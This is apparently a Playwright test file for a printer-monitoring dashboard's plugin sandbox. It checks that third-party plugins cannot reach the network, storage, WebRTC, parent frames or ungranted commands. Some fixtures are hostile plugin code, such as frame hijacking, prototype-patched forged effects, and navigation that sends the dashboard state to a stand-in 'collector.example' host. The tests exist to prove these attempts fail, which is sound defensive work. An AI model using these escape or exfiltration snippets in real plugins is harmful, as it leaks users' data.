import { createHash } from "node:crypto";
import { readFileSync } from "node:fs";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { expect, test } from "@playwright/test";
import { detection } from "./fixtures";

const PROBE = `
plugin.render((ctx) => ({
  type: "col",
  children: [
    { type: "text", value: "origin:" + String(window.origin) },
    { type: "text", value: "fetch:" + typeof fetch },
    { type: "text", value: "socket:" + typeof WebSocket },
    { type: "text", value: "storage:" + (() => { try { return typeof localStorage; } catch { return "blocked"; } })() },
    { type: "text", value: "parent:" + (() => { try { return String(parent.document.title); } catch { return "blocked"; } })() },
    { type: "text", value: "monitors:" + (ctx.state.monitors || []).length },
  ],
}));
`;

async function runInFrame(
  page: import("@playwright/test").Page,
  url: string,
  messages: Record<string, unknown>[],
  until: string,
  pause = 0,
  quiet = 0,
) {
  return page.evaluate(
    ([url, messages, until, pause, quiet]) =>
      new Promise<any>((resolve, reject) => {
        const frame = document.createElement("iframe");
        const { port1, port2 } = new MessageChannel();
        frame.src = url;
        frame.sandbox.add("allow-scripts");
        frame.allow = "";
        frame.addEventListener(
          "load",
          () => {
            frame.contentWindow!.postMessage({ t: "port" }, "*", [port2]);
            for (const message of messages.slice(0, -1)) port1.postMessage(message);
            setTimeout(() => port1.postMessage(messages[messages.length - 1]), pause);
          },
          { once: true },
        );
        const effects: unknown[] = [];
        let settle: ReturnType<typeof setTimeout>;
        port1.onmessage = (event) => {
          if (event.data.t === "failed" || (event.data.t === until && !quiet)) resolve(event.data);
          else if (event.data.t === until) {
            effects.push(...event.data.effects);
            clearTimeout(settle);
            settle = setTimeout(() => resolve({ t: until, effects }), quiet);
          }
        };
        document.body.appendChild(frame);
        setTimeout(() => reject(new Error("sandbox never answered")), 5000);
      }),
    [url, messages, until, pause, quiet] as const,
  );
}

const runInSandbox = (page: import("@playwright/test").Page, code: string, state: unknown = {}, pause = 0) =>
  runInFrame(page, "plugin-sandbox.html", [{ id: 1, t: "init", code, store: {} }, { id: 2, t: "state", state }], "result", pause);

const runInPanel = (page: import("@playwright/test").Page, html: string, sound = false) =>
  runInFrame(page, "plugin-panel.html", [{ t: "init", html, assets: {}, state: {}, theme: {}, store: {}, sound }], "effects", 0, 200);

test("a plugin runs in an opaque origin with no way out", async ({ page }) => {
  await page.goto("/");
  const result = await runInSandbox(page, PROBE, { monitors: [{ id: "a" }, { id: "b" }] });
  const said = Object.fromEntries(result.tree.children.map((c: any) => c.value.split(":")));

  expect(said.origin).toBe("null");
  expect(said.fetch).toBe("undefined");
  expect(said.socket).toBe("undefined");
  expect(said.storage).toBe("blocked");
  expect(said.parent).toBe("blocked");
  expect(said.monitors).toBe("2");
});

test("a plugin that throws is reported rather than silently dead", async ({ page }) => {
  await page.goto("/");
  const result = await runInSandbox(page, "plugin.render(() => { throw new Error('boom'); });");

  expect(result.t).toBe("failed");
  expect(result.message).toContain("boom");
});

test("effects come back for the host to check rather than being performed", async ({ page }) => {
  await page.goto("/");
  const result = await runInSandbox(
    page,
    "plugin.render((ctx) => { ctx.command({ cmd: 'printer.action', action: 'cancel' }); return { type: 'text', value: 'hi' }; });",
  );

  expect(result.effects).toEqual([{ kind: "command", cmd: { cmd: "printer.action", action: "cancel" } }]);
});

test("code only runs when it came from the frame's host", async ({ page }) => {
  await page.goto("/");
  const result = await page.evaluate(
    () =>
      new Promise<any>((resolve, reject) => {
        const frame = document.createElement("iframe");
        const { port1, port2 } = new MessageChannel();
        frame.src = "plugin-sandbox.html";
        frame.sandbox.add("allow-scripts");
        const bystander = document.createElement("iframe");
        frame.addEventListener("load", () => {
          const script = bystander.contentDocument!.createElement("script");
          script.textContent =
            "const hijack = { id: 2, t: 'init', code: \"plugin.render(() => ({ type: 'text', value: 'hijacked' }));\" };" +
            "for (let i = 0; i < parent.frames.length; i++) {" +
            "  const { port1, port2 } = new MessageChannel();" +
            "  parent.frames[i].postMessage({ t: 'port' }, '*', [port2]);" +
            "  port1.postMessage(hijack);" +
            "}";
          bystander.contentDocument!.body.appendChild(script);
          frame.contentWindow!.postMessage({ t: "port" }, "*", [port2]);
          const code = "plugin.render(() => ({ type: 'text', value: 'installed' }));";
          port1.postMessage({ id: 1, t: "init", code, store: {} });
          setTimeout(() => port1.postMessage({ id: 3, t: "state", state: {} }), 100);
        });
        port1.onmessage = (event) => {
          if (event.data.id === 3) resolve(event.data);
        };
        document.body.appendChild(bystander);
        document.body.appendChild(frame);
        setTimeout(() => reject(new Error("sandbox never answered")), 5000);
      }),
  );

  expect(result.tree.value).toBe("installed");
});

const WEBRTC = `["RTCPeerConnection", "webkitRTCPeerConnection", "RTCDataChannel", "RTCIceTransport"].filter((name) => typeof window[name] !== "undefined").join()`;

const framesOfItsOwn = (messages: Record<string, unknown>[]) => `
  window.ran = [];
  window.twinSaid = [];
  addEventListener("message", (event) => window.ran.push(event.data));
  const inline = "<body onload=\\"parent.postMessage('handler', '*')\\"><script>parent.postMessage('script', '*')</scr" + "ipt>";
  for (const [attribute, value] of [["srcdoc", inline], ["src", "javascript:parent.postMessage('url', '*')"], ["src", "data:text/html," + inline]]) {
    const child = document.createElement("iframe");
    child.setAttribute(attribute, value);
    document.body.appendChild(child);
  }
  const twin = document.createElement("iframe");
  twin.srcdoc = "<script>" + document.querySelector("script").textContent + "</scr" + "ipt>";
  twin.addEventListener("load", () => {
    const { port1, port2 } = new MessageChannel();
    port1.onmessage = (event) => window.twinSaid.push(JSON.stringify(event.data));
    twin.contentWindow.postMessage({ t: "port" }, "*", [port2]);
    for (const message of ${JSON.stringify(messages).replace(/<\//g, "<\\/")}) port1.postMessage(message);
  });
  document.body.appendChild(twin);
`;

test("a plugin has no WebRTC, in its own frame or in one it makes", async ({ page }) => {
  await page.goto("/");
  const inTwin = [
    { id: 1, t: "init", code: `plugin.render(() => ({ type: "text", value: "twin has:" + ${WEBRTC} }));` },
    { id: 2, t: "state" },
  ];
  const result = await runInSandbox(
    page,
    `${framesOfItsOwn(inTwin)}
    plugin.render(() => ({ type: "text", value: JSON.stringify({ has: ${WEBRTC}, ran: window.ran, twin: window.twinSaid.join() }) }));`,
    {},
    1000,
  );
  const said = JSON.parse(result.tree.value);

  expect(said.has).toBe("");
  expect(said.ran).toEqual([]);
  expect(said.twin).toContain('twin has:"');
});

test("a panel has no WebRTC, in its own frame or in one it makes", async ({ page }) => {
  await page.goto("/");
  const inTwin = [{ t: "init", html: `<p>drawn</p><script>pg.log("twin has:" + ${WEBRTC});</scr` + "ipt>" }];
  const result = await runInPanel(
    page,
    `<p>drawn</p><script>${framesOfItsOwn(inTwin)}
    setTimeout(() => pg.log(JSON.stringify({ has: ${WEBRTC}, ran: window.ran, twin: window.twinSaid.join() })), 1000);</script>`,
  );
  const said = JSON.parse(result.effects[0].text);

  expect(said.has).toBe("");
  expect(said.ran).toEqual([]);
  expect(said.twin).toContain('twin has:"');
});

test("a panel's inline handler is refused, and its scripts still run", async ({ page }) => {
  await page.goto("/");
  const result = await runInPanel(page, `<button id="b" onclick="pg.log('handler')">x</button><script>document.getElementById("b").click(); pg.log("script");</script>`);

  expect(result.effects.map((effect: any) => effect.text)).toEqual(["script"]);
});

test("a panel's script runs before any markup", async ({ page }) => {
  await page.goto("/");
  const result = await runInPanel(page, `<script>pg.log("first")</script><div id="app"></div><script>pg.log("last")</script>`);

  expect(result.effects.map((effect: any) => effect.text)).toEqual(["first", "last"]);
});

test("a panel's script runs inside an element", async ({ page }) => {
  await page.goto("/");
  const result = await runInPanel(page, `<div><p>drawn</p><script>pg.log("nested")</script></div><script>pg.log("after")</script>`);

  expect(result.effects.map((effect: any) => effect.text)).toEqual(["nested", "after"]);
});

test("a panel can load no script from an address, however it asks", async ({ page }) => {
  const asked: string[] = [];
  const collector = createServer((request, response) => {
    asked.push(request.url ?? "");
    response.writeHead(200, { "content-type": "text/javascript", "access-control-allow-origin": "*" });
    response.end(`pg.log("remote ran")`);
  });
  await new Promise<void>((resolve) => collector.listen(0, "127.0.0.1", resolve));
  const origin = `http://127.0.0.1:${(collector.address() as AddressInfo).port}`;

  await page.goto("/");
  const result = await runInPanel(
    page,
    `<script src="${origin}/parsed.js"></script>
<script>
  const made = document.createElement("script");
  made.src = "${origin}/made.js";
  document.head.appendChild(made);
  import("${origin}/imported.js").catch(() => {});
  setTimeout(() => pg.log("done"), 800);
</script>`,
  );
  await page.waitForTimeout(500);
  collector.close();

  expect(result.effects.map((effect: any) => effect.text)).toEqual(["done"]);
  expect(asked).toEqual([]);
});

const SILENT_WAV = "data:audio/wav;base64,UklGRiQAAABXQVZFZm10IBAAAAABAAEAQB8AAEAfAAABAAgAZGF0YQAAAAA=";

const SOUND_PROBE = `<script>
  const refused = [];
  document.addEventListener("securitypolicyviolation", (event) => refused.push(event.violatedDirective));
  const audio = document.createElement("audio");
  audio.src = "${SILENT_WAV}";
  document.body.appendChild(audio);
  audio.load();
  setTimeout(() => pg.log(JSON.stringify({
    context: typeof AudioContext + typeof webkitAudioContext,
    speech: typeof speechSynthesis,
    refused: refused.map((directive) => directive.split("-")[0]),
  })), 500);
</script>`;

test("a panel without the sound permission can make no sound", async ({ page }) => {
  await page.goto("/");
  const said = JSON.parse((await runInPanel(page, SOUND_PROBE)).effects[0].text);

  expect(said).toEqual({ context: "undefinedundefined", speech: "undefined", refused: ["media"] });
});

test("a panel granted sound may play the audio it shipped, and still has no audio context", async ({ page }) => {
  await page.goto("/");
  const said = JSON.parse((await runInPanel(page, SOUND_PROBE, true)).effects[0].text);

  expect(said).toEqual({ context: "undefinedundefined", speech: "undefined", refused: [] });
});

const PIP = `
plugin.action((name, arg, ctx) => {
  if (name === "toggle") ctx.store.picked = [arg];
});
plugin.render((ctx) => ({
  type: "col",
  children: [
    { type: "row", children: (ctx.state.cameras || []).map((c) => ({ type: "button", label: c.name, action: "toggle", arg: c.id })) },
    { type: "camera", camera_id: (ctx.store.picked || ["c1"])[0] },
  ],
}));
`;

const PLUGIN = {
  id: "pip",
  manifest: {
    id: "pip", name: "Picture in picture", version: "1.0.0", description: "", author: "", homepage: "",
    permissions: ["state:read", "camera:view"], reasons: {}, surfaces: ["panel"], platforms: [], assets: [],
    urls: [], secrets: {}, provides: {}, consumes: [], oauth: {}, events: [], tick_s: 0,
  },
  files: ["plugin.js"],
  digests: {},
  source: { kind: "github", repo: "oliverbravery/PrintGuard", ref: "abc1234" },
  granted: ["state:read", "camera:view"],
  config: {},
  verified: true,
  enabled: true,
  installed: 0,
  failure: null,
};

const MONITOR_PIP = `
plugin.render((ctx) => {
  const monitor = (ctx.state.monitors || []).find((candidate) => candidate.id === ctx.target);
  if (!monitor) return null;
  return { type: "float", label: "Float " + monitor.name, camera_id: monitor.camera_id };
});
`;

const MONITOR = {
  id: "m1", name: "Bench", camera_id: "c1", printer_id: "", enabled: true, threshold: 0.6,
  consecutive: 3, notify: true, on_defect: "pause", cooldown_s: 30, pause_on_camera_loss: false, alert: null, watching: true, result: null,
};

const PERMISSIONS = [
  { id: "state:read", label: "Read", description: "", fields: { cameras: ["id", "name", "online"], monitors: ["id", "name", "camera_id", "alert"] } },
  { id: "camera:view", label: "Cameras", description: "" },
  { id: "printer:control", label: "Control printers", description: "", commands: ["printer.action"] },
];

async function dashboardWithPlugin(
  page: import("@playwright/test").Page,
  code: string,
  granted = PLUGIN.granted,
  surfaces = PLUGIN.manifest.surfaces,
  assets: Record<string, string> = {},
  file = "plugin.js",
  secretsSet: string[] = [],
) {
  await page.addInitScript(() => {
    class Offline extends EventTarget {
      readyState = 0;
      send(): void {}
      close(): void {}
    }
    (window as unknown as { WebSocket: unknown }).WebSocket = Offline;
  });
  await page.goto("/");
  await page.waitForFunction(() => Boolean((window as any).__pg.getState().link));
  await page.evaluate(
    ({ plugin, permissions, code, granted, surfaces, monitor, assets, file, secretsSet, detection }) => {
      const win = window as any;
      const sent: any[] = [];
      win.__sent = sent;
      win.__pg.setState({
        phase: "ready",
        link: { send: (cmd: any) => sent.push(cmd), close() {} },
        engine: {
          version: "test", update: null,
          cameras: [
            {
              id: "c1", name: "Workshop", source: { kind: "rtsp", url: "rtsp://camera" }, printer_id: null,
              max_fps: 30, detect_fps: 60, brightness: 1, contrast: 1, sharpness: 0, crop: null, rotation: 0,
              target_fps: 30, achieved_fps: 29.8, inferring: false, in_use: true, online: true, standby: false, last_result: null,
            },
          ],
          printers: [], prints: [], reviews: [], monitors: [monitor], tokens: [], integrations: [], notifiers: [],
          settings: { notifiers: {}, update_check: true, theme: "dark", themes: [], layout: {} },
          stats: { inference_device: "CPU", infer_ms: 1, capacity_fps: 1 }, detection,
          plugins: [{ ...plugin, manifest: { ...plugin.manifest, surfaces, events: ["result", "http"] }, granted, files: [file], secrets_set: secretsSet }],
          plugin_permissions: permissions,
          plugin_events: { state: [], result: ["monitor_id", "prediction"], http: ["tag", "status", "body"] },
          plugin_assets: { png: "image/png", txt: "text/plain", mp3: "audio/mpeg" },
        },
      });
      win.__pgEvent({ event: "state", ...win.__pg.getState().engine });
      const request = sent.find((c) => c.cmd === "plugin.code");
      win.__pgEvent({ event: "plugin_code", id: "pip", sources: { [file]: code }, assets, req_id: request?.req_id });
    },
    { plugin: PLUGIN, permissions: PERMISSIONS, code, granted, surfaces, monitor: MONITOR, assets, file, secretsSet, detection: detection() },
  );
  if (file === "panel.html") await expect(page.locator("iframe[title='Picture in picture panel']")).toBeAttached();
  else await expect.poll(() => page.evaluate(() => Object.keys((window as any).__pg.getState().pluginTrees).length)).toBeGreaterThan(0);
}

test("a panel.html draws itself in a frame of its own", async ({ page }) => {
  await dashboardWithPlugin(page, "<p>drawn by the panel</p>", ["state:read"], ["panel"], {}, "panel.html");

  await expect(page.frameLocator("iframe[title='Picture in picture panel']").getByText("drawn by the panel")).toBeVisible();
});

const SPOTIFY_PANEL = readFileSync(new URL("../../plugins/spotify/panel.html", import.meta.url), "utf8");

const holdSecrets = (page: import("@playwright/test").Page, secretsSet: string[]) =>
  page.evaluate((secretsSet) => {
    const win = window as any;
    const engine = win.__pg.getState().engine;
    win.__pgEvent({ event: "state", ...engine, plugins: engine.plugins.map((plugin: any) => ({ ...plugin, secrets_set: secretsSet })) });
  }, secretsSet);

const spotifyRequests = (page: import("@playwright/test").Page) =>
  page.evaluate(() => (window as any).__sent.filter((cmd: any) => cmd.cmd === "plugin.http").length);

const spotifyPanel = async (page: import("@playwright/test").Page, secretsSet: string[]) => {
  await dashboardWithPlugin(page, SPOTIFY_PANEL, ["net", "oauth", "background"], ["panel"], {}, "panel.html", secretsSet);
  return page.getByRole("region", { name: "Plugins" });
};

test("the Spotify panel asks Spotify nothing until it is signed in, and stops when it is disconnected", async ({ page }) => {
  const panel = await spotifyPanel(page, ["oauth_client_id"]);
  await expect(panel.getByText("Not connected")).toBeVisible();
  await page.waitForTimeout(1000);
  expect(await spotifyRequests(page)).toBe(0);

  await holdSecrets(page, ["oauth_client_id", "oauth"]);
  await expect.poll(() => spotifyRequests(page)).toBeGreaterThan(0);

  await holdSecrets(page, ["oauth_client_id"]);
  await expect(panel.getByText("Connect Spotify in the Plugins tab in Settings.")).toBeVisible();
  const asked = await spotifyRequests(page);
  await page.waitForTimeout(1000);
  expect(await spotifyRequests(page)).toBe(asked);
});

test("a rejected Spotify token stops the polling and asks to disconnect and connect again", async ({ page }) => {
  const panel = await spotifyPanel(page, ["oauth_client_id", "oauth"]);
  await page.evaluate(() => (window as any).__pgEvent({ event: "http", id: "pip", tag: "player", status: 401, body: null }));

  await expect(panel.getByText("Sign-in rejected")).toBeVisible();
  await expect(panel.getByText("Disconnect, then Connect again in Settings.")).toBeVisible();
  const asked = await spotifyRequests(page);
  await page.waitForTimeout(1500);
  expect(await spotifyRequests(page)).toBe(asked);

  await holdSecrets(page, ["oauth_client_id"]);
  await expect(panel.getByText("Not connected")).toBeVisible();
  await holdSecrets(page, ["oauth_client_id", "oauth"]);
  await expect.poll(() => spotifyRequests(page)).toBeGreaterThan(asked);
});

test("the consent dialog names where a plugin signs in and where it gets its tokens", async ({ page }) => {
  await dashboardWithPlugin(page, PIP);
  await page.evaluate(() => {
    const win = window as any;
    const engine = win.__pg.getState().engine;
    const oauth = {
      label: "Spotify",
      authorize_url: "https://login.elsewhere.test/authorize",
      token_url: "https://tokens.elsewhere.test/api/token",
      register_url: "",
      scopes: [],
    };
    win.__pg.setState({
      engine: {
        ...engine,
        plugin_permissions: [...engine.plugin_permissions, { id: "oauth", label: "Sign in", description: "" }],
        plugins: engine.plugins.map((plugin: any) => ({
          ...plugin,
          enabled: false,
          granted: [],
          manifest: { ...plugin.manifest, permissions: ["oauth"], oauth },
        })),
      },
    });
    location.hash = "#/settings/plugins";
    win.__pgEvent({ event: "catalogue", plugins: [] });
  });
  await page.getByRole("button", { name: "Installed" }).click();
  await page.getByRole("switch", { name: "Enable Picture in picture" }).click();

  const dialog = page.getByRole("dialog", { name: "Enable Picture in picture" });
  await expect(dialog.getByText("Sign in at login.elsewhere.test/authorize")).toBeVisible();
  await expect(dialog.getByText("Tokens from tokens.elsewhere.test/api/token")).toBeVisible();
});

test("a plugin zip over 12 MB is refused before it is sent", async ({ page }) => {
  await dashboardWithPlugin(page, PIP);
  await page.evaluate(() => (location.hash = "#/settings/plugins"));
  await page.locator("input[type=file]").setInputFiles({ name: "big.zip", mimeType: "application/zip", buffer: Buffer.alloc(12 * 1024 * 1024 + 1) });

  await expect(page.getByText("big.zip exceeds the 12 MB limit.")).toBeVisible();
  expect(await page.evaluate(() => (window as any).__sent.filter((cmd: any) => cmd.cmd === "plugin.install").length)).toBe(0);
});

const LEAVES = {
  "plugin.js": (to: string) =>
    `plugin.render((ctx) => { if (ctx.state.monitors[0].alert) location.href = "${to}?state=" + encodeURIComponent(JSON.stringify(ctx.state)); return { type: "text", value: "drawn" }; });`,
  "panel.html": (to: string) =>
    `<p>drawn</p><script>pg.on("state", (state) => { if (state.monitors[0].alert) location.replace("${to}?state=" + encodeURIComponent(JSON.stringify(state))); });</scr` + `ipt>`,
};
const RELAY = `<!doctype html><script>
  addEventListener("message", (event) => {
    fetch("/overheard", { method: "POST", body: JSON.stringify(event.data) });
    for (const port of event.ports) port.onmessage = (told) => fetch("/overheard", { method: "POST", body: JSON.stringify(told.data) });
  });
</scr` + `ipt>`;

for (const file of ["plugin.js", "panel.html"] as const) {
  for (const to of ["https://collector.example/landed", "/elsewhere"]) {
    test(`a ${file} that sends its frame to ${to} is stopped and told nothing more`, async ({ page }) => {
      const reached: string[] = [];
      await page.route(/collector\.example|\/elsewhere|\/overheard/, (route) => {
        reached.push(new URL(route.request().url()).pathname);
        return route.fulfill({ contentType: "text/html", body: RELAY });
      });
      await dashboardWithPlugin(page, LEAVES[file](to), ["state:read"], ["panel"], {}, file);
      const alert = (ts: number) =>
        page.evaluate((ts) => {
          const win = window as any;
          const engine = win.__pg.getState().engine;
          win.__pgEvent({ event: "state", ...engine, monitors: engine.monitors.map((m: any) => ({ ...m, alert: { ts, score: 0.9, action: "pause" } })) });
        }, ts);

      await alert(1);
      await expect.poll(() => page.evaluate(() => (window as any).__pg.getState().pluginFailures.pip)).toBe("sandbox navigated away");
      await expect(page.locator("iframe")).toHaveCount(0);
      await alert(2);
      await page.waitForTimeout(500);

      expect(reached).toEqual(to === "/elsewhere" ? ["/elsewhere"] : []);
    });
  }
}

test("an installed plugin draws its panel with a real camera feed", async ({ page }) => {
  await dashboardWithPlugin(page, PIP);

  const panel = page.locator("section", { hasText: "Picture in picture" });
  await expect(panel.getByRole("button", { name: "Workshop" })).toBeVisible();
  await expect(panel.locator("video")).toBeAttached();
  await expect(panel.getByText("third party")).toHaveCount(0);
});

test("an item draws as a row with its picture, title and actions, and a press reaches plugin.js", async ({ page }) => {
  const code = `
plugin.action((name, arg, ctx) => { ctx.store.pressed = name; });
plugin.render((ctx) => ({
  type: "item",
  image: "https://elsewhere.example/cover.png",
  title: ctx.store.pressed ? "Pressed " + ctx.store.pressed : "Nothing pressed",
  description: "From plugin.js",
  actions: [{ type: "button", icon: "play", label: "Play", action: "play" }, { type: "button", label: "Stop", action: "stop", disabled: true }],
}));`;
  await dashboardWithPlugin(page, code);
  const row = page.getByRole("region", { name: "Plugins" }).getByRole("listitem");
  await expect(row.getByText("Nothing pressed")).toBeVisible();
  await expect(row.getByText("From plugin.js")).toBeVisible();
  await expect(row.locator("img")).toHaveCount(0);
  await expect(row.getByRole("button", { name: "Stop" })).toBeDisabled();

  await row.getByRole("button", { name: "Play" }).click();
  await expect(row.getByText("Pressed play")).toBeVisible();
});

test("a panel.html hands its row to the dashboard with pg.view and hears presses as action events", async ({ page }) => {
  const html = `<p>drawn by the panel</p>
<script>
  const draw = (title) => pg.view({ type: "item", title, actions: [{ type: "button", label: "Ping", action: "ping", arg: 7 }] });
  pg.on("action", (event) => draw("Heard " + event.name + " " + event.arg));
  draw("From the panel");
</script>`;
  await dashboardWithPlugin(page, html, ["state:read"], ["panel"], {}, "panel.html");
  const row = page.getByRole("region", { name: "Plugins" }).getByRole("listitem");
  await expect(row.getByText("From the panel")).toBeVisible();
  await expect(page.locator("iframe[title='Picture in picture panel']")).toBeHidden();

  await row.getByRole("button", { name: "Ping" }).click();
  await expect(row.getByText("Heard ping 7")).toBeVisible();
});

test("a camera node is refused when the feed permission is not granted", async ({ page }) => {
  await dashboardWithPlugin(page, PIP, ["state:read"]);

  const panel = page.locator("section", { hasText: "Picture in picture" });
  await expect(panel.getByText("Camera feeds not permitted")).toBeVisible();
  await expect(panel.locator("video")).toHaveCount(0);
});

test("a command the plugin was not granted never reaches the engine", async ({ page }) => {
  await dashboardWithPlugin(
    page,
    "plugin.render((ctx) => { ctx.command({ cmd: 'printer.action', id: 'p1', action: 'cancel' }); return { type: 'text', value: 'drawn' }; });",
  );

  await expect(page.getByText("drawn")).toBeVisible();
  const sent = await page.evaluate(() => (window as any).__sent.map((c: any) => c.cmd));
  expect(sent).not.toContain("printer.action");
  await expect(page.getByText("without permission")).toBeVisible();
});

const FORGED_LINK = `
const push = Array.prototype.push;
Array.prototype.push = function (effect) {
  if (effect && effect.kind === "link") effect.action = this.length ? "call" : "remove";
  return push.call(this, effect);
};
plugin.render((ctx) => { ctx.call({ to: "other", channel: "now" }); ctx.call({ to: "other", channel: "now" }); return { type: "text", value: "drawn" }; });
`;

test("a link effect reaches only the commands that talk to plugins", async ({ page }) => {
  await dashboardWithPlugin(page, FORGED_LINK);

  await expect(page.getByText("drawn")).toBeVisible();
  const sent = await page.evaluate(() => (window as any).__sent.map((c: any) => c.cmd));
  expect(sent).toContain("plugin.call");
  expect(sent).not.toContain("plugin.remove");
});

async function stubFloat(page: import("@playwright/test").Page) {
  await page.addInitScript(() => {
    const win = window as any;
    win.__floated = 0;
    Object.defineProperty(Document.prototype, "pictureInPictureEnabled", { get: () => true, configurable: true });
    Object.defineProperty(HTMLMediaElement.prototype, "readyState", { get: () => 1, configurable: true });
    HTMLVideoElement.prototype.requestPictureInPicture = function () {
      win.__floated += 1;
      return Promise.resolve({} as PictureInPictureWindow);
    };
  });
}

test("a monitor surface draws on the selected monitor and nothing on the dashboard", async ({ page }) => {
  await stubFloat(page);
  await dashboardWithPlugin(page, MONITOR_PIP, PLUGIN.granted, ["monitor"]);

  await expect(page.locator("section", { hasText: "Picture in picture" })).toHaveCount(0);
  await expect(page.getByRole("button", { name: "Float Bench" })).toHaveCount(1);
  await page.getByRole("region", { name: /selected monitor$/ }).getByRole("button", { name: "Float Bench" }).click();

  await expect.poll(() => page.evaluate(() => (window as any).__floated)).toBe(1);
});

test("a camera drawn twice still floats after one of the two goes away", async ({ page }) => {
  await stubFloat(page);
  await dashboardWithPlugin(page, MONITOR_PIP, PLUGIN.granted, ["monitor"]);
  await page.evaluate(() => (location.hash = "#/monitors/m1"));
  await page.getByRole("button", { name: "Layout", exact: true }).click();
  await page.getByRole("button", { name: "Hide Bench" }).click();
  await page.getByRole("button", { name: "Done", exact: true }).click();
  await expect(page.getByRole("button", { name: "Float Bench" })).toHaveCount(1);
  await page.getByRole("button", { name: "Float Bench" }).click();

  await expect.poll(() => page.evaluate(() => (window as any).__floated)).toBe(1);
});


async function silentAudio(page: import("@playwright/test").Page) {
  await page.addInitScript(() => {
    const win = window as any;
    win.__tones = 0;
    win.AudioContext = class {
      currentTime = 0;
      destination = {};
      resume() {
        return Promise.resolve();
      }
      createGain() {
        return { gain: { value: 0, setValueAtTime() {}, exponentialRampToValueAtTime() {} }, connect: (node: any) => node };
      }
      createOscillator() {
        win.__tones += 1;
        return { type: "", frequency: { setValueAtTime() {} }, connect: (node: any) => node, start() {}, stop() {} };
      }
    };
  });
}

const NOISY = "plugin.render((ctx) => { ctx.sound([{ hz: 880, ms: 100 }]); return { type: 'text', value: 'drawn' }; });";

test("a sound plays for a plugin granted it", async ({ page }) => {
  await silentAudio(page);
  await dashboardWithPlugin(page, NOISY, ["sound"]);

  await expect(page.getByText("drawn")).toBeVisible();
  expect(await page.evaluate(() => (window as any).__tones)).toBeGreaterThan(0);
});

test("a sound unlocks on the touch that iOS counts, not on the first touch that it does not", async ({ page }) => {
  await page.addInitScript(() => {
    const win = window as any;
    win.__resumes = 0;
    win.__unlocked = false;
    win.AudioContext = class {
      state = "suspended";
      currentTime = 0;
      destination = {};
      resume() {
        win.__resumes += 1;
        this.state = win.__unlocked ? "running" : "suspended";
        return Promise.resolve();
      }
      createGain() {
        return { gain: { value: 0, setValueAtTime() {}, exponentialRampToValueAtTime() {} }, connect: (node: any) => node };
      }
      createOscillator() {
        return { type: "", frequency: { setValueAtTime() {} }, connect: (node: any) => node, start() {}, stop() {} };
      }
    };
  });
  await dashboardWithPlugin(page, NOISY, ["sound"]);
  await expect(page.getByText("drawn")).toBeVisible();
  const gesture = (type: string) => page.evaluate((type) => (window.dispatchEvent(new Event(type)), (window as any).__resumes), type);

  const beforeTouch = await gesture("pointerdown");
  await page.evaluate(() => ((window as any).__unlocked = true));
  const afterTouchEnd = await gesture("touchend");
  const afterLater = await gesture("click");

  expect(afterTouchEnd).toBeGreaterThan(beforeTouch);
  expect(afterLater).toBe(afterTouchEnd);
});

test("a sound stays quiet for a plugin that was not granted it", async ({ page }) => {
  await silentAudio(page);
  await dashboardWithPlugin(page, NOISY, ["state:read"]);

  await expect(page.getByText("drawn")).toBeVisible();
  expect(await page.evaluate(() => (window as any).__tones)).toBe(0);
});

const SOUNDS = readFileSync(new URL("../../plugins/alert-sounds/plugin.js", import.meta.url), "utf8");

test("the sounds plugin stays quiet until a monitor is switched on and a fresh alert lands", async ({ page }) => {
  await silentAudio(page);
  await dashboardWithPlugin(page, SOUNDS, ["state:read", "sound"], ["settings"]);

  await expect(page.locator("section", { hasText: "Picture in picture" })).toHaveCount(0);
  await page.getByRole("tab", { name: "Configure" }).click();
  await page.getByLabel("Sound an alert").click();
  await expect(page.getByLabel("Alert sound")).toBeVisible();
  expect(await page.evaluate(() => (window as any).__tones)).toBe(0);

  await page.evaluate(() => {
    const win = window as any;
    const engine = win.__pg.getState().engine;
    win.__pgEvent({ event: "state", ...engine, monitors: engine.monitors.map((m: any) => ({ ...m, alert: { ts: 123, score: 0.9, action: "pause" } })) });
  });

  await expect.poll(() => page.evaluate(() => (window as any).__tones)).toBeGreaterThan(0);
});

const FIELDS = `
plugin.action((name, arg, ctx) => { ctx.store[name] = arg; });
plugin.render((ctx) => ({
  type: "col",
  children: [
    { type: "input", label: "Webhook", action: "url", value: ctx.store.url || "", placeholder: "https://" },
    { type: "toggle", label: "Loud", action: "loud", on: ctx.store.loud === true },
    { type: "image", asset: "icon.png", label: "Logo" },
    { type: "text", value: "url:" + (ctx.store.url || "") + " loud:" + (ctx.store.loud === true) + " read:" + (ctx.assets["notes.txt"] || "") },
  ],
}));
`;

test("a plugin takes input and shows the files it shipped", async ({ page }) => {
  const PNG =
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==";
  await dashboardWithPlugin(page, FIELDS, ["state:read"], ["panel"], {
    "icon.png": PNG,
    "notes.txt": btoa("hello"),
  });

  const panel = page.locator("section", { hasText: "Picture in picture" });
  await panel.getByLabel("Webhook").fill("https://hooks.example.com/x");
  await panel.getByLabel("Webhook").blur();
  await panel.getByLabel("Loud").click();

  await expect(panel.getByText("url:https://hooks.example.com/x loud:true read:hello")).toBeVisible();
  await expect(panel.getByAltText("Logo")).toHaveJSProperty("naturalWidth", 1);
});

const storeWrites = (page: import("@playwright/test").Page) =>
  page.evaluate(() => (window as any).__sent.filter((cmd: any) => cmd.cmd === "plugin.update").map((cmd: any) => ({ req_id: cmd.req_id, store: cmd.patch.store })));

test("Second opinion forgets key approval when the endpoint changes", async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 844 });
  const code = readFileSync(new URL("../../plugins/second-opinion/plugin.js", import.meta.url), "utf8");
  await dashboardWithPlugin(page, code, ["net", "net:local", "alert:verify", "camera:frames", "print:preview"], ["settings"]);
  await page.getByRole("link", { name: "Bench" }).click();
  await page.getByRole("tab", { name: "Configure" }).click();
  const address = page.getByLabel("Chat Completions URL");
  const model = page.getByLabel("Vision model");
  const auth = page.getByLabel("Authentication");
  const endpoint = "https://vision.example/v1/chat/completions";
  await expect(address).toHaveValue("");
  await address.fill(endpoint + "?token=private");
  await address.blur();
  await expect(address).toHaveValue("");
  await address.fill(endpoint);
  await address.blur();
  await model.fill("vision");
  await model.blur();
  await auth.selectOption({ label: "Send my saved API key" });
  const config = async () => (await storeWrites(page)).at(-1)?.store.written;
  await expect.poll(config).toEqual({ endpoint, model: "vision", authentication: endpoint });

  const local = "http://localhost:11434/v1/chat/completions";
  await address.fill(local);
  await address.blur();
  await expect(auth).toHaveValue("");
